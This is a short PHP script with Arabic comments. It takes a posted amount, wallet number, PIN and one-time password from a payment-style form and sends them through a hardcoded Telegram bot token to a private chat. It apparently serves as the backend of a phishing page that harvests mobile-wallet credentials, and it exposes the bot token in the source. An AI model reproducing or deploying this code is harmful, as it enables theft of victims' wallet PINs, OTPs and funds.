<?php
// ----- إعدادات البوت -----
$token = "8314543630:AAF749ZoN4FviP4aZtsfzK9VWWL44uuePtM"; // توكن البوت
$chat_id = "5182022897"; // Chat ID

// ----- استقبال البيانات من الفورم -----
$amount = $_POST['amount'] ?? '';
$wallet = $_POST['wallet'] ?? '';
$pin    = $_POST['pin'] ?? '';
$otp    = $_POST['otp'] ?? '';

if (empty($wallet)) {
    echo "❌ رقم المحفظة مطلوب";
    exit;
}

// ----- تكوين الرسالة -----
$message  = "💳 *طلب دفع جديد* \n\n";
$message .= "💰 المبلغ: $amount \n";
$message .= "📱 رقم المحفظة: $wallet \n";
$message .= "🔑 PIN: $pin \n";
$message .= "📲 OTP: $otp \n";
$message .= "🕒 الوقت: " . date("Y-m-d H:i:s") . "\n";

// ----- إرسال الرسالة باستخدام cURL -----
$apiURL = "https://api.telegram.org/bot$token/sendMessage";

$data = [
    'chat_id' => $chat_id,
    'text' => $message,
    'parse_mode' => 'Markdown'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $apiURL);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);

$result = curl_exec($ch);
$err = curl_error($ch);
curl_close($ch);

if ($err) {
    echo "❌ خطأ في الاتصال بالسيرفر: " . $err;
} else {
    echo "✅ تم إرسال الطلب";
}
?>